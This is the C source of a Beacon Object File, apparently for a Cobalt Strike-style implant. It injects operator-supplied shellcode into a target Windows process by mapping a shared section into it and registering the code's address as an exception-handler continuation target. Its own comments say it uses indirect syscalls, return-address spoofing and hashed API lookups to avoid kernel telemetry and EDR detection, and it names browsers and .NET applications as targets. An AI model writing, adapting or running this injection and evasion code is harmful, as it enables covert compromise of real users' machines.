/*
 * eh-pivot -- Cross-process EH Continuation Target registration for
 *             shellcode execution via CET exception-handler validation.
 *
 * Novel primitive chain (VM-validated on Windows 11 Build 29716):
 *
 *   1. Shared section dual-map: local RW write -> remote RX map.
 *      Avoids ALLOCVM_REMOTE and WRITEVM_REMOTE ETW-TI events entirely.
 *
 *   2. NtSetInformationProcess(ProcessDynamicEHContinuationTargets, 101)
 *      registers the mapped shellcode address as a legitimate EH
 *      continuation target in the remote CET-compatible process.
 *      The kernel accepts arbitrary addresses without validating
 *      they are mapped or executable at registration time.
 *
 * Undocumented findings exploited:
 *   - Kernel does not validate target address at registration time
 *   - Non-CETCOMPAT attacker can register in CETCOMPAT target
 *   - PROCESS_SET_INFORMATION (0x0200) alone suffices for EHCT
 *   - Self-process blocked; cross-process succeeds (asymmetry)
 *   - Standard user can register in same-user CETCOMPAT processes
 *
 * ETW-TI profile:
 *   Fires: MapViewRemote (lower priority per OPSEC 6.1)
 *          SetInformationProcess (class 101 -- unusual/unmonitored)
 *   Does NOT fire: ALLOCVM_REMOTE, WRITEVM_REMOTE, PROTECTEXECVM,
 *                  SetContextThread, QueueApcThread
 *
 * Target requirement: CET_COMPAT (IMAGE_DLLCHARACTERISTICS_EX bit 0
 * in PE debug directory type 20).  Applies to Chrome, Edge, .NET 6+,
 * modern MSVC-compiled applications.
 *
 * Args (operator):
 *   1. int:    target PID
 *   2. binary: shellcode
 *
 * Returns the remote RX address for use by a separate execution
 * trigger (TP_WORK tampering, Instrumentation Callback, etc.).
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (self-contained, no winternl.h)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} BOF_CID;

/* EH Continuation Target structures (undocumented / under-documented). */
typedef struct {
    ULONG_PTR TargetAddress;
    ULONG_PTR Flags;
} EHCT_ENTRY;

typedef struct {
    USHORT     NumberOfTargets;
    USHORT     Reserved;
    ULONG      Reserved2;
    EHCT_ENTRY *Targets;
} EHCT_INFO;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define EHCT_ADD                       0x1u
#define EHCT_PROCESSED                 0x2u
#define PROCESS_DYNAMIC_EH_CT_CLASS    101

#define ACCESS_SET_INFO                0x0200u  /* PROCESS_SET_INFORMATION */
#define ACCESS_VM_OP                   0x0008u  /* PROCESS_VM_OPERATION   */
#define OPEN_MASK                      (ACCESS_SET_INFO | ACCESS_VM_OP)

/* Section access: local RW map + remote RX map. */
#define SEC_ACCESS  (0x0002u | 0x0004u | 0x0008u)  /* MAP_WRITE|MAP_READ|MAP_EXECUTE */

#ifndef SEC_COMMIT
#define SEC_COMMIT                     0x08000000u
#endif

/* ======================================================================
 * Infrastructure headers (order: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

#define H_NtOpenProcess              0x5003c058u
#define H_NtSetInformationProcess    0xbb7a48b8u

/* ======================================================================
 * cli4bofs EAX zeroing -- volatile prevents dead-store elimination.
 * ====================================================================== */

static volatile int g_init = 1;

/* ======================================================================
 * Helpers (zero CRT dependency)
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    int         pid     = 0;
    char       *sc      = NULL;
    int         scLen   = 0;

    PVOID       ntdll   = NULL;

    SC_ENTRY    sc_op;    /* NtOpenProcess              */
    SC_ENTRY    sc_cs;    /* NtCreateSection            */
    SC_ENTRY    sc_mv;    /* NtMapViewOfSection         */
    SC_ENTRY    sc_uv;    /* NtUnmapViewOfSection       */
    SC_ENTRY    sc_sip;   /* NtSetInformationProcess    */
    SC_ENTRY    sc_cl;    /* NtClose                    */

    HANDLE      hTarget  = NULL;
    HANDLE      hSec     = NULL;
    PVOID       localView = NULL;
    PVOID       remoteView = NULL;
    SIZE_T      localSz  = 0;
    SIZE_T      remoteSz = 0;
    LARGE_INTEGER secSz;
    NTSTATUS    st;

    BOF_OA      oa;
    BOF_CID     cid;

    EHCT_ENTRY  ehTarget;
    EHCT_INFO   ehInfo;

    /* ---- Null-args guard (COFFLoader passes go(NULL, 0)) ----------- */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    pid = BeaconDataInt(&parser);
    sc  = BeaconDataExtract(&parser, &scLen);

    if (pid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad pid");
        g_init = 0; return;
    }
    if (!sc || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "e0a");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtOpenProcess,           &sc_op)  ||
        !sc_resolve(ntdll, H_NtCreateSection,         &sc_cs)  ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,      &sc_mv)  ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection,    &sc_uv)  ||
        !sc_resolve(ntdll, H_NtSetInformationProcess, &sc_sip) ||
        !sc_resolve(ntdll, H_NtClose,                 &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "e0b");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "e0c");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ================================================================
     * Step 1: NtOpenProcess -- minimal access mask 0x0208
     *         (PROCESS_SET_INFORMATION | PROCESS_VM_OPERATION)
     *
     * SET_INFORMATION: required for EHCT registration.
     * VM_OPERATION:    required for section mapping.
     * No VM_WRITE, no QUERY, no suspicious masks.
     * ================================================================ */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;

    st = ISYSCALL4(&sc_op,
        &hTarget,
        OPEN_MASK,
        &oa,
        &cid);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        g_init = 0; return;
    }

    /* ================================================================
     * Step 2: NtCreateSection -- anonymous, PAGE_EXECUTE_READWRITE.
     *
     * RWX section protection is required to allow both a local RW
     * view (for writing) and a remote RX view (for execution).
     * This is the standard shared-section dual-map pattern from
     * OPSEC 5.1.  The alternative (NtWriteVirtualMemory) fires
     * WRITEVM_REMOTE which is a higher-priority detection event.
     *
     * Size rounded up to page boundary for clean mapping.
     * ================================================================ */
    secSz.QuadPart = (LONGLONG)((scLen + 0xFFF) & ~0xFFF);
    if (secSz.QuadPart < 0x1000)
        secSz.QuadPart = 0x1000;

    st = ISYSCALL7(&sc_cs,
        &hSec,
        SEC_ACCESS,
        NULL,                   /* ObjectAttributes (anon)    */
        &secSz,
        PAGE_EXECUTE_READWRITE, /* max protection for dual-map */
        SEC_COMMIT,
        NULL);                  /* FileHandle (anon section)  */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 3: Map local RW view, copy shellcode.
     *
     * Write is a pure memory operation -- zero WRITEVM_REMOTE event.
     * ================================================================ */
    st = ISYSCALL10(&sc_mv,
        hSec,
        (HANDLE)(LONG_PTR)-1,   /* NtCurrentProcess           */
        &localView,
        0, 0, NULL,             /* ZeroBits, CommitSize, Off  */
        &localSz,
        2,                      /* ViewUnmap                  */
        0,                      /* AllocationType             */
        PAGE_READWRITE);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    bof_cpy((volatile BYTE *)localView, (const BYTE *)sc, (SIZE_T)scLen);

    /* ================================================================
     * Step 4: Unmap local view -- shellcode committed to section pages.
     * ================================================================ */
    st = ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
    localView = NULL;
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 5: Map RX view into target process.
     *
     * ETW-TI: MapViewRemote fires (lower priority per OPSEC 6.1).
     * No ALLOCVM_REMOTE, no PROTECTEXECVM.
     * ================================================================ */
    st = ISYSCALL10(&sc_mv,
        hSec,
        hTarget,
        &remoteView,
        0, 0, NULL,             /* ZeroBits, CommitSize, Off  */
        &remoteSz,
        2,                      /* ViewUnmap                  */
        0,                      /* AllocationType             */
        PAGE_EXECUTE_READ);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 6: Register shellcode address as EH continuation target.
     *
     * NtSetInformationProcess(ProcessDynamicEHContinuationTargets, 101)
     *
     * ETW-TI: SetInformationProcess event fires but class 101 is an
     * unusual/unmonitored info class.  No APC/thread/context events.
     *
     * Target must be a CET_COMPAT process (ExDllChars bit 0 in PE
     * debug directory type 20).  Returns STATUS_NOT_SUPPORTED
     * (0xC00000BB) for non-CETCOMPAT targets.
     * ================================================================ */
    bof_zero((volatile BYTE *)&ehTarget, sizeof(ehTarget));
    ehTarget.TargetAddress = (ULONG_PTR)remoteView;
    ehTarget.Flags         = EHCT_ADD;

    bof_zero((volatile BYTE *)&ehInfo, sizeof(ehInfo));
    ehInfo.NumberOfTargets = 1;
    ehInfo.Targets         = &ehTarget;

    st = ISYSCALL4(&sc_sip,
        hTarget,
        PROCESS_DYNAMIC_EH_CT_CLASS,
        &ehInfo,
        (ULONG)sizeof(ehInfo));
    if (st != 0) {
        /* 0xC00000BB = STATUS_NOT_SUPPORTED (target not CET_COMPAT)
         * 0xC0000022 = STATUS_ACCESS_DENIED (access mask or self-process) */
        BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Verify registration was processed by kernel. */
    if ((ehTarget.Flags & EHCT_PROCESSED) == 0) {
        BeaconPrintf(CALLBACK_ERROR, "e7");
        goto cleanup;
    }

    /* ---- Success --------------------------------------------------- */
    ISYSCALL1(&sc_cl, hSec);    hSec    = NULL;
    ISYSCALL1(&sc_cl, hTarget); hTarget = NULL;

    BeaconPrintf(CALLBACK_OUTPUT,
        "0x%llx %d",
        (unsigned long long)(ULONG_PTR)remoteView,
        scLen);

    g_init = 0;
    return;

    /* ---- Error cleanup --------------------------------------------- */
cleanup:
    if (localView)  ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
    if (remoteView) ISYSCALL2(&sc_uv, hTarget, remoteView);
    if (hSec)       ISYSCALL1(&sc_cl, hSec);
    if (hTarget)    ISYSCALL1(&sc_cl, hTarget);
    g_init = 0;

#endif /* _WIN64 */
}
